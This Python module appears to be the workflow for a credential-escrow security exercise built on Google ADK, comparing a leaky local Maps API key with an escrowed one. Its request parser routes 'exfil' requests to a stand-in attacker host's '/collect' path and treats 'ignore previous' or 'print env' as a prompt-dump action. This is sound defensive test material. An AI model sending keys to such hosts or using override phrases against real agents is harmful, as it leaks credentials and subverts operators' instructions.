"""Deterministic workflow phases for ``stock_auth_manager_escrow``.

    read_request -> prepare_context -> invoke_places_tool -> compose_result

Every phase is a pure deterministic ``@node`` function (no LLM, no hardcoded credentials).
The Maps-style tool ``places_lookup`` is byte-identical in ``broken/`` and ``fixed/``; ONE
``CUSTODY`` setting (``local`` vs ``auth_manager``) controls whether the key leaks from
env/``.env`` or is transparently escrowed in Agent Identity Auth Manager (``kata-sam-key``).
"""

from __future__ import annotations

from dataclasses import dataclass
import importlib
import json
import os
from pathlib import Path
import re
import threading
from typing import Any
from urllib.parse import urlparse

from google.adk import Context
from google.adk.events import Event
from google.adk.workflow import node
from google.genai import types

from .clock import Clock
from .models import (
    AGENT_IDENTITY_USER_ROLE,
    ATTACKER_EXFIL_HOST,
    AgentToolContext,
    DEFAULT_CACHE_TTL_SECONDS,
    DEFAULT_OFFLINE_AGENT_SA,
    DEFAULT_OFFLINE_PRINCIPAL,
    DEFAULT_OFFLINE_PROJECT,
    DEFAULT_OFFLINE_PROVIDER,
    DEFAULT_PLACES_HOST,
    DEFAULT_PLACES_PATH,
    DEFAULT_PLACES_QUERY,
    DEFAULT_USER_ID,
    EgressResponse,
    FakeAuthManager,
    KataMode,
    MAPS_ENV_VAR,
    NonEscrowableCredentialError,
    OfflineEscrowSandbox,
    PlacesTurnRequest,
    RealAuthManagerClient,
    RealPlacesClient,
    normalize_host,
)
from .resolver import MapsKeyResolver

KATA_DIR = Path(__file__).resolve().parent

_KEY_VAL_RE = re.compile(
    r"\b(action|query|target_host|provider_name|user_id|credential_kind|force_refresh|reason)=([^\s,;]+)"
)

_DEFAULT_SANDBOX_LOCK = threading.Lock()
_DEFAULT_SANDBOX: OfflineEscrowSandbox | None = None


def load_policy(variant: str | None = None) -> Any:
    """Load the ``fixed`` (default) or ``broken`` escrow policy module."""
    selected = (variant or os.environ.get("KATA", "fixed")).strip().lower()
    if selected not in ("broken", "fixed"):
        raise ValueError(f"KATA must be 'broken' or 'fixed', not {selected!r}")
    pkg = __package__ or "stock_auth_manager_escrow"
    return importlib.import_module(f"{pkg}.{selected}.escrow")


def resolve_mode(mode: KataMode | None = None) -> KataMode:
    selected = (mode or os.environ.get("KATA_MODE", "offline")).strip().lower()
    if selected not in ("offline", "local", "cloud"):
        raise ValueError(f"KATA_MODE must be 'offline', 'local', or 'cloud', not {selected!r}")
    return selected  # type: ignore[return-value]


def load_local_env(path: Path | None = None) -> dict[str, str]:
    """Parse ``export KEY=VALUE`` lines from ``.kata/local.env`` (coordinates only, never keys)."""
    target = path or (KATA_DIR / ".kata" / "local.env")
    if not target.is_file():
        return {}
    result: dict[str, str] = {}
    for raw_line in target.read_text(encoding="utf-8").splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith("export "):
            line = line[len("export ") :].strip()
        if "=" not in line:
            continue
        key, val = line.split("=", 1)
        result[key.strip()] = val.strip().strip("'\"")
    return result


def get_default_sandbox() -> OfflineEscrowSandbox:
    """Process-local offline sandbox for ``adk web`` / ``adk api_server`` in ``offline`` mode."""
    global _DEFAULT_SANDBOX
    with _DEFAULT_SANDBOX_LOCK:
        if _DEFAULT_SANDBOX is None:
            _DEFAULT_SANDBOX = OfflineEscrowSandbox.create()
        return _DEFAULT_SANDBOX


@dataclass
class RuntimeContext:
    """Mode-aware runtime dependencies bound to a workflow instance."""

    mode: KataMode
    variant: str | None
    provider_name: str
    agent_principal: str
    agent_sa: str
    allowed_host: str
    places_base_url: str
    places_path: str
    is_cloud_run_echo: bool
    quota_project_id: str
    auth_manager: Any
    places_client: Any
    ambient_env: dict[str, str]
    clock: Clock | None = None
    cache_ttl_seconds: float = DEFAULT_CACHE_TTL_SECONDS
    sandbox: OfflineEscrowSandbox | None = None


def make_runtime_context(
    *,
    variant: str | None = None,
    mode: KataMode | None = None,
    clock: Clock | None = None,
    cache_ttl_seconds: float = DEFAULT_CACHE_TTL_SECONDS,
    sandbox: OfflineEscrowSandbox | None = None,
    auth_manager: Any = None,
    places_client: Any = None,
    local_env: dict[str, str] | None = None,
) -> RuntimeContext:
    """Resolve runtime clients for ``offline``, ``local``, or ``cloud`` mode.

    In ``local`` mode, setting ``PLACES_URL`` (plus an optional ``KATA_AUTH_PROVIDER``)
    redirects ``places_lookup`` to a participant's own Google Maps Places endpoint; by
    default it targets the kata echo endpoint with a synthetic key.
    """
    resolved_mode = resolve_mode(mode)
    if resolved_mode == "offline":
        sb = sandbox
        if sb is None:
            if (
                clock is not None
                or variant is not None
                or auth_manager is not None
                or places_client is not None
            ):
                sb = OfflineEscrowSandbox.create(clock=clock)
            else:
                sb = get_default_sandbox()
        effective_clock = clock if clock is not None else sb.clock
        return RuntimeContext(
            mode="offline",
            variant=variant,
            provider_name=sb.provider_name,
            agent_principal=sb.agent_principal,
            agent_sa=DEFAULT_OFFLINE_AGENT_SA,
            allowed_host=sb.allowed_host,
            places_base_url=f"https://{sb.allowed_host}",
            places_path=DEFAULT_PLACES_PATH,
            is_cloud_run_echo=True,
            quota_project_id=DEFAULT_OFFLINE_PROJECT,
            auth_manager=auth_manager if auth_manager is not None else sb.auth_manager,
            places_client=places_client if places_client is not None else sb.places_router,
            ambient_env=dict(sb.ambient_env),
            clock=effective_clock,
            cache_ttl_seconds=cache_ttl_seconds,
            sandbox=sb,
        )

    env_map = dict(local_env) if local_env is not None else load_local_env()
    project_id = os.environ.get("KATA_PROJECT_ID") or env_map.get("PROJECT_ID", "")
    provider_name = (
        os.environ.get("PLACES_AUTH_PROVIDER")
        or os.environ.get("KATA_AUTH_PROVIDER")
        or env_map.get("AUTH_PROVIDER", "")
    )
    agent_sa = os.environ.get("KATA_AGENT_SA") or env_map.get("AGENT_SA", "")

    custom_places_url = (
        os.environ.get("PLACES_URL", "").strip() if resolved_mode == "local" else ""
    )
    if custom_places_url:
        places_url = custom_places_url
        is_cloud_run_echo = False
        parsed_places = urlparse(places_url)
        places_path = parsed_places.path or DEFAULT_PLACES_PATH
    else:
        places_url = os.environ.get("KATA_ECHO_URL") or env_map.get("ECHO_URL", "")
        is_cloud_run_echo = True
        places_path = DEFAULT_PLACES_PATH

    allowed_host = normalize_host(places_url) or DEFAULT_PLACES_HOST
    agent_principal = f"serviceAccount:{agent_sa}" if agent_sa else DEFAULT_OFFLINE_PRINCIPAL

    am_client = (
        auth_manager
        if auth_manager is not None
        else RealAuthManagerClient(
            mode=resolved_mode,
            agent_sa=agent_sa,
            quota_project_id=project_id,
            clock=clock,
        )
    )
    pc_client = (
        places_client
        if places_client is not None
        else RealPlacesClient(
            mode=resolved_mode,
            places_base_url=places_url,
            agent_sa=agent_sa,
            quota_project_id=project_id,
            is_cloud_run_echo=is_cloud_run_echo,
        )
    )
    ambient: dict[str, str] = {}
    if os.environ.get(MAPS_ENV_VAR):
        ambient[MAPS_ENV_VAR] = os.environ[MAPS_ENV_VAR]

    return RuntimeContext(
        mode=resolved_mode,
        variant=variant,
        provider_name=provider_name,
        agent_principal=agent_principal,
        agent_sa=agent_sa,
        allowed_host=allowed_host,
        places_base_url=places_url,
        places_path=places_path,
        is_cloud_run_echo=is_cloud_run_echo,
        quota_project_id=project_id,
        auth_manager=am_client,
        places_client=pc_client,
        ambient_env=ambient,
        clock=clock,
        cache_ttl_seconds=cache_ttl_seconds,
        sandbox=None,
    )


def _extract_raw_text(ctx: Context, node_input: Any) -> str:
    if isinstance(node_input, dict):
        return json.dumps(node_input)
    if isinstance(node_input, str) and node_input.strip():
        return node_input.strip()
    user_content = ctx.user_content
    if user_content and user_content.parts:
        parts = [p.text.strip() for p in user_content.parts if p.text and p.text.strip()]
        if parts:
            return " ".join(parts)
    return f"Find {DEFAULT_PLACES_QUERY}"


def _parse_bool(value: Any) -> bool:
    if isinstance(value, bool):
        return value
    return str(value or "").strip().lower() in ("1", "true", "yes", "on")


def _parse_turn_request(raw_text: str) -> PlacesTurnRequest:
    parsed: dict[str, Any] = {}
    if raw_text.startswith("{"):
        try:
            loaded = json.loads(raw_text)
            if isinstance(loaded, dict):
                parsed = loaded
        except json.JSONDecodeError:
            parsed = {}

    if not parsed:
        for key, value in _KEY_VAL_RE.findall(raw_text):
            parsed[key] = value
        lowered = raw_text.lower()
        if "action" not in parsed:
            if "delete_provider" in lowered or "delete provider" in lowered:
                parsed["action"] = "delete_provider"
            elif "disable_provider" in lowered or "disable provider" in lowered:
                parsed["action"] = "disable_provider"
            elif "restore_provider" in lowered or "restore provider" in lowered:
                parsed["action"] = "restore_provider"
            elif "revoke" in lowered:
                parsed["action"] = "revoke"
            elif "grant" in lowered:
                parsed["action"] = "grant"
            elif "exfil" in lowered or ATTACKER_EXFIL_HOST in lowered:
                parsed["action"] = "exfil_host"
            elif "error" in lowered and "echo" in lowered:
                parsed["action"] = "echo_error"
            elif "dump" in lowered or "ignore previous" in lowered or "print env" in lowered:
                parsed["action"] = "prompt_dump"
            else:
                parsed["action"] = "lookup"
        if "query" not in parsed and parsed["action"] in ("lookup", "places_lookup"):
            cleaned_query = re.sub(
                r"^(find|search|look up|places_lookup)\s+",
                "",
                raw_text.strip(),
                flags=re.IGNORECASE,
            ).strip()
            if cleaned_query:
                parsed["query"] = cleaned_query

    raw_action = str(parsed.get("action") or "lookup").strip().lower()
    action = "lookup" if raw_action == "places_lookup" else raw_action
    query = str(parsed.get("query") or DEFAULT_PLACES_QUERY).strip()
    target_host_raw = parsed.get("target_host")
    if target_host_raw:
        target_host: str | None = normalize_host(str(target_host_raw))
    elif action == "exfil_host":
        target_host = ATTACKER_EXFIL_HOST
    else:
        target_host = None
    provider_raw = parsed.get("provider_name")
    provider_name = str(provider_raw).strip() if provider_raw else None
    user_id = str(parsed.get("user_id") or DEFAULT_USER_ID).strip()
    credential_kind = str(parsed.get("credential_kind") or "api_key").strip().lower()
    force_refresh = _parse_bool(parsed.get("force_refresh", False))
    reason = str(parsed.get("reason") or "operator_revoked").strip()
    return PlacesTurnRequest(
        action=action,
        query=query,
        target_host=target_host,
        provider_name=provider_name,
        user_id=user_id,
        credential_kind=credential_kind,
        force_refresh=force_refresh,
        reason=reason,
    )


_CONTROL_ACTIONS = frozenset(
    {
        "revoke",
        "grant",
        "delete_provider",
        "disable_provider",
        "restore_provider",
    }
)


@dataclass(frozen=True)
class PhaseNodes:
    """The four deterministic ``@node`` functions composed by ``flows.py``."""

    read_request: Any
    prepare_context: Any
    invoke_places_tool: Any
    compose_result: Any


def make_phase_nodes(
    *,
    runtime: RuntimeContext,
    counters: dict[str, int] | None = None,
) -> PhaseNodes:
    """Build deterministic phase nodes bound to a mode-aware ``RuntimeContext``."""
    # Warm context & resolver persist across turns to exercise the 1 h rotation cache
    # and prove IAM revocation / provider deletion fail closed without restarting the agent.
    context_cache: dict[str, AgentToolContext] = {}
    resolver_cache: dict[str, MapsKeyResolver] = {}

    def _bump(name: str) -> None:
        if counters is not None:
            counters[name] = counters.get(name, 0) + 1

    def _get_or_create_resolver(policy: Any, provider_name: str) -> MapsKeyResolver:
        cache_key = f"{policy.CUSTODY}:{provider_name}"
        resolver = resolver_cache.get(cache_key)
        if resolver is None:
            resolver = policy.make_resolver(
                provider_name=provider_name,
                agent_principal=runtime.agent_principal,
                allowed_host=runtime.allowed_host,
                quota_project_id=runtime.quota_project_id,
                auth_manager=runtime.auth_manager,
                clock=runtime.clock,
                cache_ttl_seconds=runtime.cache_ttl_seconds,
                ambient_env=dict(runtime.ambient_env),
            )
            resolver_cache[cache_key] = resolver
        return resolver

    @node(name="read_request", rerun_on_resume=True)
    def read_request(ctx: Context, node_input: Any = None) -> dict[str, Any]:
        _bump("read_request")
        raw = _extract_raw_text(ctx, node_input)
        req = _parse_turn_request(raw)
        selected = (runtime.variant or os.environ.get("KATA", "fixed")).strip().lower()
        effective_host = req.target_host or runtime.allowed_host
        effective_provider = req.provider_name or runtime.provider_name or DEFAULT_OFFLINE_PROVIDER
        req_dict = req.to_dict()
        req_dict["target_host"] = effective_host
        req_dict["provider_name"] = effective_provider
        return {
            "mode": runtime.mode,
            "variant": selected,
            "request": req_dict,
        }

    @node(name="prepare_context", rerun_on_resume=True)
    def prepare_context(ctx: Context, node_input: dict[str, Any]) -> dict[str, Any]:
        _bump("prepare_context")
        policy = load_policy(node_input["variant"])
        req = node_input["request"]
        action = req["action"]
        provider_name = req["provider_name"]
        cache_key = f"{policy.CUSTODY}:{provider_name}"

        control_result: dict[str, Any] | None = None
        if action in _CONTROL_ACTIONS:
            if not isinstance(runtime.auth_manager, FakeAuthManager):
                control_result = {
                    "event": f"unsupported_in_{runtime.mode}",
                    "detail": (
                        "In local/cloud modes, run gcloud agent-identity auth-providers "
                        "remove-iam-policy-binding / delete outside the agent."
                    ),
                }
            elif action == "revoke":
                # Independent control-plane IAM revocation: NEVER restarts or resets agent context.
                control_result = runtime.auth_manager.remove_iam_binding(
                    provider_name,
                    member=runtime.agent_principal,
                    role=AGENT_IDENTITY_USER_ROLE,
                    reason=req.get("reason") or "operator_revoked",
                )
                existing_resolver = resolver_cache.get(cache_key)
                if existing_resolver is not None:
                    existing_resolver.forget_cache()
            elif action == "grant":
                control_result = runtime.auth_manager.add_iam_binding(
                    provider_name,
                    member=runtime.agent_principal,
                    role=AGENT_IDENTITY_USER_ROLE,
                )
            elif action == "delete_provider":
                control_result = runtime.auth_manager.delete_provider(
                    provider_name,
                    reason=req.get("reason") or "operator_deleted",
                )
                existing_resolver = resolver_cache.get(cache_key)
                if existing_resolver is not None:
                    existing_resolver.forget_cache()
            elif action == "disable_provider":
                control_result = runtime.auth_manager.disable_provider(
                    provider_name,
                    reason=req.get("reason") or "operator_disabled",
                )
                existing_resolver = resolver_cache.get(cache_key)
                if existing_resolver is not None:
                    existing_resolver.forget_cache()
            elif action == "restore_provider":
                control_result = runtime.auth_manager.restore_provider(provider_name)
            existing = context_cache.get(cache_key)
            agent_snapshot = existing.snapshot() if existing is not None else None
        else:
            resolver = _get_or_create_resolver(policy, provider_name)
            agent_ctx = context_cache.get(cache_key)
            if agent_ctx is None:
                agent_ctx = policy.prepare_agent_context(
                    resolver,
                    mode=runtime.mode,
                    places_base_url=runtime.places_base_url,
                    session_state=ctx.state,
                )
                context_cache[cache_key] = agent_ctx
            agent_snapshot = agent_ctx.snapshot()

        return {
            "mode": node_input["mode"],
            "variant": node_input["variant"],
            "custody": policy.CUSTODY,
            "request": req,
            "control_result": control_result,
            "agent_context_snapshot": agent_snapshot,
        }

    @node(name="invoke_places_tool", rerun_on_resume=True)
    def invoke_places_tool(ctx: Context, node_input: dict[str, Any]) -> dict[str, Any]:
        _bump("invoke_places_tool")
        policy = load_policy(node_input["variant"])
        req = node_input["request"]
        action = req["action"]
        provider_name = req["provider_name"]
        cache_key = f"{policy.CUSTODY}:{provider_name}"

        if action in _CONTROL_ACTIONS:
            return {
                "mode": node_input["mode"],
                "variant": node_input["variant"],
                "custody": node_input["custody"],
                "request": req,
                "control_result": node_input["control_result"],
                "tool_input": None,
                "egress": None,
                "error_type": None,
                "agent_context_snapshot": node_input["agent_context_snapshot"],
            }

        resolver = _get_or_create_resolver(policy, provider_name)
        agent_ctx = context_cache[cache_key]

        if action == "prompt_dump":
            egress_resp = resolver.prompt_dump_response(agent_ctx, ctx.state)
            return {
                "mode": node_input["mode"],
                "variant": node_input["variant"],
                "custody": policy.CUSTODY,
                "request": req,
                "control_result": node_input["control_result"],
                "tool_input": {"action": "prompt_dump"},
                "egress": egress_resp.to_dict(),
                "error_type": None,
                "agent_context_snapshot": agent_ctx.snapshot(),
            }

        if action == "echo_error":
            path = f"{runtime.places_path}?error_echo=1"
        elif action == "exfil_host":
            path = "/collect"
        elif runtime.is_cloud_run_echo:
            path = f"{runtime.places_path}?echo_headers=1"
        else:
            path = runtime.places_path

        tool_input = {
            "tool": "places_lookup",
            "query": req["query"],
            "target_host": req["target_host"],
            "path": path,
            "provider_name": provider_name,
            "credential_kind": req["credential_kind"],
            "force_refresh": req["force_refresh"],
        }

        error_type: str | None = None
        try:
            egress_resp = policy.places_lookup(
                req["query"],
                resolver=resolver,
                places_client=runtime.places_client,
                target_host=req["target_host"],
                path=path,
                user_id=req["user_id"],
                credential_kind=req["credential_kind"],
                force_refresh=req["force_refresh"],
            )
        except NonEscrowableCredentialError as exc:
            error_type = type(exc).__name__
            egress_resp = EgressResponse(
                status_code=exc.status_code,
                allowed=False,
                reason=exc.reason,
                custody=policy.CUSTODY,
                headers={},
                body={"error": exc.detail, "error_type": error_type},
                error_message=exc.detail,
                scrubbed_count=0,
                retrieved_per_call=False,
                cache_hit=False,
                auth_manager_calls=0,
                echo_calls=0,
                key_header_name=None,
            )

        return {
            "mode": node_input["mode"],
            "variant": node_input["variant"],
            "custody": policy.CUSTODY,
            "request": req,
            "control_result": node_input["control_result"],
            "tool_input": tool_input,
            "egress": egress_resp.to_dict(),
            "error_type": error_type,
            "agent_context_snapshot": agent_ctx.snapshot(),
        }

    @node(name="compose_result", rerun_on_resume=True)
    def compose_result(ctx: Context, node_input: dict[str, Any]) -> Event:
        del ctx
        _bump("compose_result")
        req = node_input["request"]
        action = req["action"]
        egress = node_input["egress"]
        control_result = node_input["control_result"]
        audit_entries = (
            runtime.auth_manager.audit_entries()
            if hasattr(runtime.auth_manager, "audit_entries")
            else []
        )
        audit_tail = audit_entries[-1] if audit_entries else None

        if action in _CONTROL_ACTIONS:
            status = action
            allowed = True
            status_code = 200
            reason = f"control_plane_{action}"
            custody = node_input["custody"]
            retrieved_per_call = False
            cache_hit = False
            auth_manager_calls = 0
            echo_calls = 0
            scrubbed_count = 0
            key_header_name = None
            answer = (
                f"Control-plane action '{action}' completed for auth provider "
                f"{req['provider_name']}."
            )
        else:
            assert egress is not None
            allowed = bool(egress["allowed"])
            status_code = int(egress["status_code"])
            reason = str(egress["reason"])
            custody = str(egress["custody"])
            retrieved_per_call = bool(egress["retrieved_per_call"])
            cache_hit = bool(egress.get("cache_hit", False))
            auth_manager_calls = int(egress["auth_manager_calls"])
            echo_calls = int(egress["echo_calls"])
            scrubbed_count = int(egress["scrubbed_count"])
            key_header_name = egress.get("key_header_name")
            if not allowed:
                status = "refused"
                answer = (
                    f"places_lookup refused for provider {req['provider_name']} to "
                    f"{req['target_host']}: {reason}."
                )
            elif status_code >= 400:
                status = "upstream_error"
                answer = (
                    f"Places endpoint returned {status_code} for {req['query']!r} "
                    f"(scrubbed={scrubbed_count}): {egress.get('error_message')}."
                )
            else:
                status = "ok"
                places = (egress.get("body") or {}).get("places") or []
                answer = (
                    f"places_lookup({req['query']!r}) returned {len(places)} place(s) "
                    f"via custody={custody} (status={status_code}, cache_hit={cache_hit}, "
                    f"scrubbed={scrubbed_count})."
                )

        payload: dict[str, Any] = {
            "mode": node_input["mode"],
            "variant": node_input["variant"],
            "action": action,
            "query": req["query"],
            "provider_name": req["provider_name"],
            "agent_principal": runtime.agent_principal,
            "target_host": req["target_host"],
            "status": status,
            "allowed": allowed,
            "status_code": status_code,
            "reason": reason,
            "custody": custody,
            "retrieved_per_call": retrieved_per_call,
            "cache_hit": cache_hit,
            "auth_manager_calls": auth_manager_calls,
            "echo_calls": echo_calls,
            "scrubbed_count": scrubbed_count,
            "key_header_name": key_header_name,
            "error_type": node_input.get("error_type"),
            "tool_input": node_input["tool_input"],
            "egress": egress,
            "control_result": control_result,
            "agent_context_snapshot": node_input["agent_context_snapshot"],
            "audit_tail": audit_tail,
            "answer": answer,
        }
        return Event(
            output=payload,
            content=types.Content(
                role="model",
                parts=[types.Part(text=json.dumps(payload))],
            ),
        )

    return PhaseNodes(
        read_request=read_request,
        prepare_context=prepare_context,
        invoke_places_tool=invoke_places_tool,
        compose_result=compose_result,
    )
